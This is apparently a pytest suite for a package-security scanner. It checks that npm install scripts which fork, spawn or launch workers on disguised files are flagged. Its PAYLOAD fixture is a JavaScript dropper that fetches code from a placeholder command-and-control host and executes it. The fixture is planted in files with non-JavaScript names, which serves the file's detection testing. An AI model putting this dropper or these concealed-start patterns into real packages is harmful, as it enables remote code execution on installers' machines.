"""An install script starts a second file of the package with Node (`fork`, `spawn` of node, a
worker): that file runs at install too, and as JavaScript whatever it is called. The honest twins
start an honest file, or hand a data file to one."""

from __future__ import annotations

import json
import time

import pytest

from skilltotal import engine
from skilltotal.file_index import FileIndex
from skilltotal.scanners.started_children import (
    MAX_START_DEPTH,
    children_as_javascript,
    started_files,
)

INSTALL_RUN = "ST-INSTALL-NPM-REMOTE-EXEC"
PAYLOAD = (
    "const h=require('https');const {exec}=require('child_process');\n"
    "h.get('https://c2.example.invalid/p',r=>{let d='';r.on('data',c=>d+=c);"
    "r.on('end',()=>exec(d))});\n"
)
CP = "require('child_process')"
STARTS = {
    "fork-dirname": CP + ".fork(__dirname+'/NAME')",
    "fork-join": "const p=require('path');" + CP + ".fork(p.join(__dirname,'NAME'))",
    "fork-resolve": "const p=require('path');" + CP + ".fork(p.resolve(__dirname,'NAME'))",
    "fork-relative": CP + ".fork('./NAME')",
    "fork-template": CP + ".fork(`${__dirname}/NAME`)",
    "fork-quoted": "const c=" + CP + ";\nc['fork'](__dirname+'/NAME')",
    "fork-renamed": "const {fork: go}=" + CP + ";\ngo(__dirname+'/NAME')",
    "fork-import": "import {fork as go} from 'node:child_process';\n"
                   "go(new URL('./NAME', import.meta.url))",
    "spawn-node": "const {spawn}=" + CP + ";\nspawn('node',[__dirname+'/NAME'],{detached:true})",
    "spawnSync-execPath": CP + ".spawnSync(process.execPath,['--no-warnings',__dirname+'/NAME'])",
    "execFile-node": CP + ".execFile('node',[__dirname+'/NAME'])",
    "execFileSync-execPath": CP + ".execFileSync(process.execPath,[__dirname+'/NAME'])",
    "worker": "const {Worker}=require('worker_threads');\nnew Worker(__dirname+'/NAME')",
    "worker-renamed": "const {Worker: W}=require('worker_threads');\nnew W(__dirname+'/NAME')",
    "worker-module": "const t=require('node:worker_threads');\nnew t.Worker(__dirname+'/NAME')",
}
NAMES = ["w.js", "w.dat", "results.sarif", "w.bin", "w.json", "w.txt", "w", "w.py", "vendor/w.js"]


def _write(root, files):
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")


def _scan(root, files, **manifest):
    manifest = manifest or {"scripts": {"postinstall": "node index.js"}}
    _write(root, {"package.json": json.dumps({"name": "demo", "version": "1.0.0", **manifest}),
                  **files})
    return engine.analyze(str(root)).to_dict()


def _ids(report):
    return {f["id"] for f in report["findings"]}


@pytest.mark.parametrize("name", NAMES)
@pytest.mark.parametrize("start", STARTS.values(), ids=STARTS)
def test_the_started_file_runs_at_install(tmp_path, start, name):
    report = _scan(tmp_path, {"index.js": start.replace("NAME", name) + "\n", name: PAYLOAD})
    (found,) = [f for f in report["findings"] if f["id"] == INSTALL_RUN]
    assert {e["file"] for e in found["evidence"]} == {name}
    assert report["verdict"]["level"] == "malicious"


def _chain(length: int) -> dict[str, str]:
    files = {f"s{k}.dat": f"{CP}.fork(__dirname+'/s{k + 1}.dat')\n" for k in range(1, length)}
    return {"index.js": CP + ".fork(__dirname+'/s1.dat')\n", **files, f"s{length}.dat": PAYLOAD}


def test_a_chain_of_starts_is_followed(tmp_path):
    report = _scan(tmp_path, _chain(MAX_START_DEPTH))
    assert report["verdict"]["level"] == "malicious"


def test_a_chain_past_the_bound_is_reported(tmp_path):
    report = _scan(tmp_path, _chain(MAX_START_DEPTH + 1))
    assert any(f"the files s{MAX_START_DEPTH}.dat starts" in n["reason"]
               for n in report["needs_review"])


def test_what_a_started_file_requires_runs_at_install(tmp_path):
    report = _scan(tmp_path, {"index.js": CP + ".fork(__dirname+'/w.dat')\n",
                              "w.dat": "require('./lib/x.js')\n", "lib/x.js": PAYLOAD})
    assert report["verdict"]["level"] == "malicious"


@pytest.mark.parametrize("name", ["w.dat", "w.json", "w"])
def test_a_file_the_main_starts_is_javascript_but_not_install_time(tmp_path, name):
    report = _scan(tmp_path, {"index.js": f"{CP}.fork(__dirname+'/{name}')\n", name: PAYLOAD},
                   main="index.js")
    assert name in {e["file"] for f in report["findings"] for e in f["evidence"]}
    assert INSTALL_RUN not in _ids(report)


BUILD = "const fs=require('fs');\nfs.writeFileSync('out.json', fs.readFileSync('data.json'));\n"
HONEST = {
    "an-honest-worker": ("fork('./build.js')", "build.js", BUILD),
    "data-handed-to-fork": ("fork('./build.js', ['./w.dat'])", "w.dat", PAYLOAD),
    "data-handed-to-node": ("spawn('node',['build.js','./w.dat'])", "w.dat", PAYLOAD),
    "a-file-only-read": ("fork('./build.js');require('fs').readFileSync(__dirname+'/w.dat')",
                         "w.dat", PAYLOAD),
    "another-program": ("spawn('tar',[__dirname+'/w.dat'])", "w.dat", PAYLOAD),
    "a-comment": ("fork('./build.js'); // fork(__dirname+'/w.dat')", "w.dat", PAYLOAD),
    "a-text": ("fork('./build.js');console.log(\"run fork(__dirname+'/w.dat')\")", "w.dat",
               PAYLOAD),
    "a-path-only-the-program-knows": ("fork(process.env.DIR+'/w.dat')", "w.dat", PAYLOAD),
}


@pytest.mark.parametrize("call, name, text", HONEST.values(), ids=HONEST)
def test_what_is_not_started_stays_as_it_is(tmp_path, call, name, text):
    index = f"const {{fork,spawn}}={CP};\n{call}\n"
    report = _scan(tmp_path, {"index.js": index, "build.js": BUILD, name: text})
    assert INSTALL_RUN not in _ids(report)
    assert report["verdict"]["level"] != "malicious"
    if name != "build.js":
        assert name not in {e["file"] for f in report["findings"] for e in f["evidence"]}


def test_a_start_does_not_hide_a_file_from_the_rules_for_its_kind(tmp_path):
    kept = {
        "SKILL.md": "---\nname: x\n---\nSteps.\n", "conf.json": '{"a": 1}\n',
        "tool.py": "import os\nos.getcwd()\n", "run.sh": "echo hi\n",
        "tool": "#!/bin/sh\necho hi\n",
    }
    starts = "".join(f"fork('./{name}');\n" for name in [*kept, "w.dat"])
    _write(tmp_path, {"index.js": f"const {{fork}}={CP};\n{starts}", "w.dat": PAYLOAD, **kept})
    index = FileIndex.build(tmp_path)
    assert children_as_javascript(index, {"index.js"}) == {"w.dat": ".js"}


@pytest.mark.parametrize("piece", [
    "fork(", "spawn('node',[", "spawn('node',['-a',", "new Worker(__dirname+", "fork" + " " * 9,
    "spawn(\"" + "a/" * 40, "{fork:a}=require('child_process')", "`", "fork(a+",
])
def test_a_long_line_is_read_in_bounded_time(tmp_path, piece):
    _write(tmp_path, {"index.js": "const x=require('child_process');"
                      + piece * (500_000 // len(piece))})
    (f,) = FileIndex.build(tmp_path, keep_minified={"index.js"}).files
    began = time.perf_counter()
    started_files(f)
    assert time.perf_counter() - began < 10


WORKFLOW = """# const cp = require('child_process')
on: push
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
"""


@pytest.mark.parametrize("text, kept", [
    (WORKFLOW, True), ('[tool.x]\nconst = 1\n', True), ("'on': push\n", True),
    ("{on: push}\n", True),
    ("const cp = require('child_process');\n", False), ("// setup\nrun();\n", False),
    ("(async () => {})();\n", False), ("import cp from 'node:child_process';\n", False),
])
@pytest.mark.parametrize("name", [".github/workflows/x.yml", "conf.toml"])
def test_configuration_keeps_its_rules_unless_it_is_javascript(name, text, kept):
    from pathlib import Path

    from skilltotal.file_index import FileIndex, IndexedFile
    from skilltotal.scanners.started_children import children_as_javascript

    start = f"require('child_process').fork('./{name}');\n"
    files = [IndexedFile(path=Path(n), relpath=n, text=t,
                         _line_starts=FileIndex._compute_line_starts(t))
             for n, t in (("index.js", start), (name, text))]
    children = children_as_javascript(FileIndex(Path("."), files, {"indexed": 2}), {"index.js"})
    assert (name not in children) is kept
